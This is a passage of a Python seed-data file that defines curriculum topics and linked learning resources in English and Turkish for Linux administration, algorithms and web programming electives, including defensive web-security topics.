"""Departmental electives Part 1: COME 311 (Linux), COME 355 (Algorithms), COME 373 (Web Programming).

Covers confirmed `curYil=3146` Computer Engineering departmental electives:
  - COME 311 Linux System Administration and Programming (Unit 1 aliases `git-linux-cli`; Units 2–3 new)
  - COME 355 Analysis of Algorithms (3 units: asymptotics/divide-and-conquer, DP/greedy, max-flow/strings/NP)
  - COME 373 Web Programming (3 units: HTTP/HTML/CSS, JS/DOM/async, REST/DB/OWASP web security)
"""

from app.core.enums import AnswerOption, ContentType, DifficultyLevel, SupportedLanguage
from scripts.seed_types import QuestionSeed, ResourceSeed, TopicSeed

TOPICS: list[TopicSeed] = [
    # --- COME 311: Linux System Administration and Programming (Unit 1 = `git-linux-cli`, 1552..1553) ---
    {
        "slug": "come311-users-processes-systemd",
        "name": "COME 311: Linux Users, Permissions, Process Signals & Systemd Services",
        "description": (
            "UID/GID accounts (`/etc/passwd`, `/etc/shadow`, `sudoers`), octal/special permissions "
            "(`setuid`, `setgid`, sticky bit, `umask`), POSIX process states and signals (`SIGTERM`, "
            "`SIGKILL`, `SIGHUP`), and `systemd` unit files, targets, and `journalctl` diagnostics."
        ),
        "display_order": 1552,
        "prereqs": ["git-linux-cli"],
    },
    {
        "slug": "come311-bash-networking-storage",
        "name": "COME 311: Bash Automation, Cron Timers, Linux Networking & Filesystem Storage",
        "description": (
            "Defensive Bash scripting (`set -euo pipefail`, exit codes, functions, arrays), scheduled "
            "automation (`crontab`, systemd timers), `iproute2`/`ss`/firewall diagnostics, and block "
            "devices, `/etc/fstab` mounts, LVM logical volumes, and `ext4` filesystems."
        ),
        "display_order": 1553,
        "prereqs": ["come311-users-processes-systemd"],
    },
    # --- COME 355: Analysis of Algorithms (1731..1733) ---
    {
        "slug": "come355-asymptotics-divide-conquer",
        "name": "COME 355: Asymptotic Growth, Recurrences, Master Theorem & Divide-and-Conquer",
        "description": (
            "Formal `O`, `Omega`, `Theta`, `o` asymptotic bounds, substitution and recursion-tree "
            "methods, Master Theorem cases (`T(n) = a T(n/b) + f(n)`), Karatsuba multiplication, "
            "Strassen matrix product, closest-pair geometry, and amortized potential analysis."
        ),
        "display_order": 1731,
        "prereqs": ["come218-graphs-sorting"],
    },
    {
        "slug": "come355-dynamic-programming-greedy",
        "name": "COME 355: Dynamic Programming, Memoization & Greedy Exchange Proofs",
        "description": (
            "Optimal substructure and overlapping subproblems, top-down memoization vs bottom-up "
            "tabulation, 0/1 Knapsack, LCS, edit distance, matrix-chain multiplication, Bellman-Ford, "
            "activity selection, Huffman coding, and greedy exchange-argument proofs."
        ),
        "display_order": 1732,
        "prereqs": ["come355-asymptotics-divide-conquer"],
    },
    {
        "slug": "come355-network-flow-string-np",
        "name": "COME 355: Max-Flow Min-Cut, String Matching (`KMP`) & NP-Completeness",
        "description": (
            "Residual networks, augmenting paths, Ford-Fulkerson and Edmonds-Karp `O(V E^2)` max-flow, "
            "Max-Flow Min-Cut bipartite matching, Knuth-Morris-Pratt (`KMP`) prefix functions, and "
            "`P`, `NP`, `NP`-hard, polynomial-time reductions (`3-SAT`), and approximation ratios."
        ),
        "display_order": 1733,
        "prereqs": ["come355-dynamic-programming-greedy"],
    },
    # --- COME 373: Web Programming (1741..1743) ---
    {
        "slug": "come373-http-html-css-responsive",
        "name": "COME 373: HTTP Semantics, Accessible HTML5 & Responsive CSS Flexbox/Grid",
        "description": (
            "HTTP/1.1–HTTP/3 methods, status codes, caching headers, and CORS preflights, semantic "
            "HTML5 landmarks and accessible forms, CSS specificity/cascade, box model, Flexbox, "
            "2D CSS Grid, and responsive media/container queries."
        ),
        "display_order": 1741,
        "prereqs": [],
    },
    {
        "slug": "come373-javascript-dom-async-spa",
        "name": "COME 373: Modern JavaScript, DOM Event Delegation, Fetch & Async/Await",
        "description": (
            "Lexical closures, event loop microtasks vs macrotasks, DOM manipulation and event "
            "capturing/bubbling delegation, Promises, `async`/`await` error handling, `fetch` JSON "
            "requests, History API routing, and client-side state management."
        ),
        "display_order": 1742,
        "prereqs": ["come373-http-html-css-responsive"],
    },
    {
        "slug": "come373-backend-rest-db-security",
        "name": "COME 373: RESTful Backend APIs, Session/JWT Auth, ORM Persistence & Web Security",
        "description": (
            "REST resource design and idempotency, cookie sessions (`HttpOnly`, `SameSite`, `Secure`) "
            "vs signed JWT bearer tokens, parameterized SQL/ORM queries, N+1 query prevention, and "
            "OWASP defenses against XSS, CSRF, SQL injection, and broken object-level authorization."
        ),
        "display_order": 1743,
        "prereqs": ["come373-javascript-dom-async-spa", "sql-relational"],
    },
]

RESOURCES: list[ResourceSeed] = [
    # --- COME 311 Unit 2: come311-users-processes-systemd (5 EN + 2 TR) ---
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "KodeKloud: Managing Users, Groups, `/etc/passwd` & `/etc/shadow` in Linux",
        "description": (
            "Visual walkthrough of `useradd`, `usermod`, primary vs supplementary groups, UIDs, "
            "and password hash storage in `/etc/shadow`."
        ),
        "external_url": "https://www.youtube.com/watch?v=bI3Ta0-7xCw",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 18,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "NetworkChuck: `sudo`, `/etc/sudoers` & Least-Privilege User Administration",
        "description": (
            "Practical demonstration of `visudo`, wheel/sudo groups, privilege escalation audits, "
            "and multi-user permission boundaries."
        ),
        "external_url": "https://www.youtube.com/watch?v=jwnvKOjmtEA",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 16,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "ArchWiki: `systemd` Units, Targets, Dependencies & `journalctl` Administration",
        "description": (
            "Comprehensive technical reference on `[Unit]`, `[Service]`, and `[Install]` directives, "
            "service restarts, targets, and structured journal filtering."
        ),
        "external_url": "https://wiki.archlinux.org/title/Systemd",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 35,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "Linux `man-pages`: `systemctl(1)` Service & Unit Lifecycle Reference",
        "description": (
            "Authoritative manual covering `enable`, `start`, `reload-or-restart`, `mask`, and "
            "unit state inspection commands."
        ),
        "external_url": "https://man7.org/linux/man-pages/man1/systemctl.1.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "OverTheWire Bandit Wargame: Hands-On Linux Permissions, Setuid & Process Labs",
        "description": (
            "Progressive SSH lab levels practicing hidden files, ownership bits, `setuid` binaries, "
            "ports, and daemon inspection."
        ),
        "external_url": "https://overthewire.org/wargames/bandit/",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "Ali Doğan Aydın: Linux'ta Kullanıcı ve Grup Yönetimi (`useradd`, `passwd`, `sudo`)",
        "description": (
            "Linux sistemlerde kullanıcı hesapları, grup üyelikleri ve yetki devri adımlarını "
            "uygulamalı olarak gösteren Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=dEcNsCFMMRU",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 19,
    },
    {
        "topic_slug": "come311-users-processes-systemd",
        "title": "Pardus Resmi Belgelendirme Portalı: Sistem Yönetimi ve Servis Kılavuzları",
        "description": (
            "Debian tabanlı Pardus GNU/Linux dağıtımında kullanıcı, paket ve sistem servis "
            "yönetimi için Türkçe teknik kılavuzlar."
        ),
        "external_url": "https://belge.pardus.org.tr/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 25,
    },
    # --- COME 311 Unit 3: come311-bash-networking-storage (5 EN + 2 TR) ---
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "Learn Linux TV: Bash Scripting Complete Guide — Variables, Exit Codes & Conditionals",
        "description": (
            "Step-by-step shell scripting tutorial covering shebangs, exit status checks, quoting "
            "pitfalls, and automated system maintenance scripts."
        ),
        "external_url": "https://www.youtube.com/watch?v=2733cRPudvI",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 24,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "MIT Missing Semester: Shell Tools and Scripting (`find`, `grep`, Functions & Traps)",
        "description": (
            "MIT lecture notes and exercises on shell functions, globbing, exit statuses, command "
            "substitution, and diagnostic pipeline tools."
        ),
        "external_url": "https://missing.csail.mit.edu/2020/shell-tools/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 35,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "Linux `man-pages`: `crontab(5)` & `/etc/fstab(5)` Scheduling and Filesystem Tables",
        "description": (
            "Detailed specification of 5-field cron expressions, environment variables, and "
            "persistent UUID mount options in `/etc/fstab`."
        ),
        "external_url": "https://man7.org/linux/man-pages/man5/crontab.5.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 20,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "ArchWiki: Linux Network Configuration (`iproute2`, Routing, DNS & Socket Inspection)",
        "description": (
            "Advanced guide to `ip addr`, `ip route`, `ss -tulnp`, link states, and persistent "
            "interface management on Linux servers."
        ),
        "external_url": "https://wiki.archlinux.org/title/Network_configuration",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 30,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "Exercism Bash Track: Automated Shell Scripting Practice Problems",
        "description": (
            "Test-driven Bash coding exercises covering string parsing, conditionals, loops, arrays, "
            "and exit-code error handling."
        ),
        "external_url": "https://exercism.org/tracks/bash",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 40,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "Süleyman Şeker: Bash Script Dersleri — Betik Mantığı ve Otomasyon Uygulamaları",
        "description": (
            "Bash betiklerinde değişkenler, koşullu ifadeler ve temel otomasyon görevlerini "
            "örneklerle anlatan Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=CGJ8XZf8nPc",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 18,
    },
    {
        "topic_slug": "come311-bash-networking-storage",
        "title": "Linux Yaz Kampı (LKD): GNU/Linux Sistem Yönetimi ve Ağ Eğitim Materyalleri",
        "description": (
            "Linux Kullanıcıları Derneği kamp programında yer alan sistem yönetimi, kabuk betikleri "
            "ve ağ yapılandırma eğitim kaynakları."
        ),
        "external_url": "https://kamp.linux.org.tr/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 30,
    },
    # --- COME 355 Unit 1: come355-asymptotics-divide-conquer (5 EN + 2 TR) ---
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "Abdul Bari: Master Theorem for Divide-and-Conquer Recurrences",
        "description": (
            "Clear derivation and worked examples comparing `f(n)` against `n^(log_b a)` across all "
            "three Master Theorem cases."
        ),
        "external_url": "https://www.youtube.com/watch?v=OynWkEj0S-s",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 20,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "Abdul Bari: Divide-and-Conquer Strategy & Recurrence Tree Analysis",
        "description": (
            "Analyzes subproblem branching factors, combine costs, and recursion-tree depth on "
            "classic divide-and-conquer algorithms."
        ),
        "external_url": "https://www.youtube.com/watch?v=2Rr2tW9zvRg",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 18,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "MIT OCW 6.046J: Design and Analysis of Algorithms Lecture Notes",
        "description": (
            "MIT lecture notes covering divide-and-conquer, FFT, median finding in linear time, "
            "and amortized potential-method bounds."
        ),
        "external_url": "https://ocw.mit.edu/courses/6-046j-design-and-analysis-of-algorithms-spring-2015/pages/lecture-notes/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "Jeff Erickson — Algorithms: Recursion, Divide-and-Conquer & Backtracking",
        "description": (
            "Open textbook chapters with rigorous proofs for mergesort, quicksort, Quickselect, "
            "Karatsuba multiplication, and recurrence solving."
        ),
        "external_url": "https://jeffe.cs.illinois.edu/teaching/algorithms/",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 40,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "MIT OCW 6.046J Problem Sets: Asymptotics & Divide-and-Conquer Exercises",
        "description": (
            "Graduate-prep problem sets testing recurrence bounds, Strassen/Karatsuba variants, "
            "and amortized data-structure analysis."
        ),
        "external_url": "https://ocw.mit.edu/courses/6-046j-design-and-analysis-of-algorithms-spring-2015/pages/assignments/",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 50,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "BilgisayarKavramları: Algoritma Analizi ve Big-O Karmaşıklık Hesabı",
        "description": (
            "Asimptotik büyüme sınıfları (`O`, `Omega`, `Theta`) ve en kötü durum zaman "
            "karmaşıklığını anlatan Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=3bhBo9YCTpo",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 17,
    },
    {
        "topic_slug": "come355-asymptotics-divide-conquer",
        "title": "BilgisayarKavramları: Master Teoremi (Ana Teorem) ile Rekürans Çözümü",
        "description": (
            "Böl ve yönet algoritmalarındaki özyineleme bağıntılarının Master Teoremi ile adım "
            "adım çözümünü gösteren Türkçe video."
        ),
        "external_url": "https://www.youtube.com/watch?v=yfIbsFfOTt8",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 16,
    },
    # --- COME 355 Unit 2: come355-dynamic-programming-greedy (5 EN + 2 TR) ---
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "MIT OCW 6.006: Greedy Algorithms & Minimum Spanning Tree Exchange Proofs",
        "description": (
            "MIT lecture explaining optimal substructure, greedy-choice properties, cut-respecting "
            "light edges, and MST correctness."
        ),
        "external_url": "https://www.youtube.com/watch?v=tKwnms5iRBU",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 48,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "Jeff Erickson — Algorithms Chapter 3: Dynamic Programming",
        "description": (
            "Rigorous chapter developing subset sum, edit distance, optimal binary search trees, "
            "and space-optimized bottom-up DP tables."
        ),
        "external_url": "https://jeffe.cs.illinois.edu/teaching/algorithms/book/03-dynprog.pdf",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "Jeff Erickson — Algorithms Chapter 4: Greedy Algorithms & Exchange Arguments",
        "description": (
            "Detailed proofs showing why earliest-finish-time scheduling and Huffman trees succeed "
            "while naive greedy heuristics fail."
        ),
        "external_url": "https://jeffe.cs.illinois.edu/teaching/algorithms/book/04-greedy.pdf",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 40,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "CP-Algorithms: Introduction to Dynamic Programming, States & Transitions",
        "description": (
            "Concise engineering guide to state formulation, memoization vs tabulation, and "
            "reconstructing optimal DP choices."
        ),
        "external_url": "https://cp-algorithms.com/dynamic_programming/intro-to-dp.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "AtCoder Educational DP Contest: 26 Graded Dynamic Programming Problems",
        "description": (
            "Benchmark problem set spanning 1D/2D knapsack, LCS, longest path on DAGs, bitmask DP, "
            "and tree DP with automated judging."
        ),
        "external_url": "https://atcoder.jp/contests/dp",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 60,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "Koray Kara: Dinamik Programlamaya Giriş — Memoization, Tablolama ve Uzay Optimizasyonu",
        "description": (
            "Örtüşen alt problemler, yukarıdan aşağıya memoization ve aşağıdan yukarıya tablolama "
            "tekniklerini karşılaştıran Türkçe ders."
        ),
        "external_url": "https://www.youtube.com/watch?v=JkHCDroTV4E",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 26,
    },
    {
        "topic_slug": "come355-dynamic-programming-greedy",
        "title": "BilgisayarKavramları: Açgözlü Yaklaşım (Greedy Algorithms) ve Uygulamaları",
        "description": (
            "Açgözlü algoritmaların yerel optimum seçimi ve dinamik programlama ile farklarını "
            "inceleyen Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=lHekAvSFdL8",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 18,
    },
    # --- COME 355 Unit 3: come355-network-flow-string-np (5 EN + 2 TR) ---
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "William Fiset: Ford-Fulkerson Max-Flow, Residual Graphs & Augmenting Paths",
        "description": (
            "Animated trace of forward/backward residual edges, bottleneck capacities, and the "
            "Max-Flow Min-Cut theorem."
        ),
        "external_url": "https://www.youtube.com/watch?v=LdOnanfc5TM",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 16,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "CP-Algorithms: Edmonds-Karp `O(V E^2)` Maximum Flow Implementation",
        "description": (
            "Explains why shortest-path BFS augmentation bounds total augmentations to `O(V E)` and "
            "provides complete C++ code."
        ),
        "external_url": "https://cp-algorithms.com/graph/edmonds_karp.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "CP-Algorithms: Prefix Function (`pi`) & Knuth-Morris-Pratt (`KMP`) String Matching",
        "description": (
            "Derives the `O(n + m)` border array construction and linear-time pattern search "
            "without text pointer backtracking."
        ),
        "external_url": "https://cp-algorithms.com/string/prefix-function.html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "Jeff Erickson — Algorithms Chapter 10: Maximum Flows & Minimum Cuts",
        "description": (
            "Formal proof of the Max-Flow Min-Cut duality, capacity scaling, and bipartite/disjoint-path "
            "reductions."
        ),
        "external_url": "https://jeffe.cs.illinois.edu/teaching/algorithms/book/10-maxflow.pdf",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "VisuAlgo Max-Flow Visualizer & Interactive Graph Exercises",
        "description": (
            "Step-by-step Ford-Fulkerson, Edmonds-Karp, and Dinic interactive simulations with "
            "self-check quiz challenges."
        ),
        "external_url": "https://visualgo.net/en/maxflow",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 30,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "Emre Sermutlu: NP Sınıfı, Polinom Zamanlı Doğrulama ve İndirgemeler",
        "description": (
            "`P`, `NP` ve `NP-Complete` karar problemlerini sertifika doğrulama kavramıyla anlatan "
            "Türkçe üniversite dersi."
        ),
        "external_url": "https://www.youtube.com/watch?v=D6-ATyUH2J4",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 22,
    },
    {
        "topic_slug": "come355-network-flow-string-np",
        "title": "Maksimum Akış (Max-Flow) Problemi ve Artık Ağ (Residual Network) Çözümü",
        "description": (
            "Kaynak-hedef ağlarında artırma yolları ve minimum kesit kapasitesi hesabını örnek "
            "üzerinde gösteren Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=dmDLR42h1B0",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 24,
    },
    # --- COME 373 Unit 1: come373-http-html-css-responsive (5 EN + 2 TR) ---
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "Traversy Media: CSS Flexbox Crash Course — Axes, Alignment & Responsive Cards",
        "description": (
            "Hands-on walkthrough of `flex-direction`, `justify-content`, `align-items`, `flex-grow`, "
            "and responsive navigation/card layouts."
        ),
        "external_url": "https://www.youtube.com/watch?v=3YW65K6LcIA",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 36,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "MDN Web Docs: An Overview of HTTP — Requests, Responses, Headers & Statelessness",
        "description": (
            "Canonical overview of HTTP client-server architecture, request methods, status-code "
            "classes, caching, and cookies."
        ),
        "external_url": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Overview",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "web.dev Learn HTML: Semantic Landmarks, Accessible Forms & Document Structure",
        "description": (
            "Modern Google Chrome engineering course on semantic HTML5 landmarks, form labels, "
            "tables, and accessibility tree semantics."
        ),
        "external_url": "https://web.dev/learn/html",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 35,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "web.dev Learn CSS: Specificity, Cascade, Grid, Container Queries & Sizing",
        "description": (
            "In-depth reference on modern CSS cascade layers, specificity calculation, intrinsic "
            "sizing, CSS Grid tracks, and container queries."
        ),
        "external_url": "https://web.dev/learn/css",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 40,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "CSS Grid Garden: 28 Interactive 2D Grid Layout Coding Levels",
        "description": (
            "Browser-based coding exercises practicing `grid-template-columns`, `fr` units, `span`, "
            "and named grid areas."
        ),
        "external_url": "https://cssgridgarden.com/",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 30,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "Yazılım Bilimi: HTML5, CSS3, Flexbox ve Responsive Web Tasarım Eğitimi",
        "description": (
            "Semantik HTML etiketleri, CSS kutu modeli, Flexbox hizalama ve duyarlı (responsive) "
            "tasarım ilkelerini anlatan Türkçe ders."
        ),
        "external_url": "https://www.youtube.com/watch?v=y745R3Lv9WI",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come373-http-html-css-responsive",
        "title": "MDN Web Docs Türkçe: HTTP Protokolü ve HTML Belge Yapısı Rehberi",
        "description": (
            "HTTP istek-yanıt döngüsü, durum kodları ve web mimarisinin temellerini açıklayan "
            "Türkçe MDN belgelendirmesi."
        ),
        "external_url": "https://developer.mozilla.org/tr/docs/Web/HTTP",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 25,
    },
    # --- COME 373 Unit 2: come373-javascript-dom-async-spa (5 EN + 2 TR) ---
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "Traversy Media: Async JavaScript Crash Course — Callbacks, Promises & `async`/`await`",
        "description": (
            "Explains non-blocking I/O, Promise chaining, `Promise.all`, and `try`/`catch` error "
            "handling with `async`/`await`."
        ),
        "external_url": "https://www.youtube.com/watch?v=PoRJizFvM7s",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "The Modern JavaScript Tutorial (`javascript.info`): Modifying the Document & DOM Tree",
        "description": (
            "Detailed guide to DOM querying, `DocumentFragment` batching, event bubbling/delegation, "
            "and safe `textContent` updates."
        ),
        "external_url": "https://javascript.info/document",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 35,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "The Modern JavaScript Tutorial (`javascript.info`): `async`/`await` & Microtask Queue",
        "description": (
            "Covers `async` function return semantics, `await` suspension on the microtask queue, "
            "and concurrent request orchestration."
        ),
        "external_url": "https://javascript.info/async-await",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.ADVANCED,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 25,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "MDN Web Docs: Using the Fetch API — Headers, Status Checks & `AbortController`",
        "description": (
            "Shows why `fetch()` only rejects on network failure (requiring `response.ok` checks), "
            "streaming JSON bodies, and request cancellation."
        ),
        "external_url": "https://developer.mozilla.org/en-US/docs/Web/API/Fetch_API/Using_Fetch",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 20,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "Exercism JavaScript Track: Closures, Promises, Array Pipelines & Async Drills",
        "description": (
            "Automated unit-tested JavaScript coding exercises practicing closures, immutability, "
            "Promises, and asynchronous transformations."
        ),
        "external_url": "https://exercism.org/tracks/javascript",
        "content_type": ContentType.EXERCISE,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.EN,
        "estimated_minutes": 45,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "PROTOTURK (Tayfun Erbilen): JavaScript Promise, `fetch` ve `async`/`await`",
        "description": (
            "Asenkron JavaScript mimarisini, `fetch` ile REST API tüketimini ve hata yönetimini "
            "anlatan Türkçe ders videosu."
        ),
        "external_url": "https://www.youtube.com/watch?v=abyMOwipR9E",
        "content_type": ContentType.VIDEO,
        "difficulty": DifficultyLevel.INTERMEDIATE,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 34,
    },
    {
        "topic_slug": "come373-javascript-dom-async-spa",
        "title": "MDN Web Docs Türkçe: JavaScript Dil Rehberi ve DOM Temelleri",
        "description": (
            "Kapanışlar (closures), olay döngüsü, diziler ve tarayıcı API'leri için Türkçe teknik "
            "başvuru kılavuzu."
        ),
        "external_url": "https://developer.mozilla.org/tr/docs/Web/JavaScript",
        "content_type": ContentType.ARTICLE,
        "difficulty": DifficultyLevel.BEGINNER,
        "language": SupportedLanguage.TR,
        "estimated_minutes": 25,
    },
    # --- COME 373 Unit 3: come373-backend-rest-db-security (5 EN + 2 TR) ---
    {
        "topic_slug": "come373-backend-rest-db-security",
        "title": "Harvard CS50W: SQL, Models, Migrations & ORM Relationships in Web Backends",
        "description": (
            "Full Harvard lecture covering relational schemas, ORM queries, migrations, race "
            "conditions, and SQL injection mitigation."
        ),
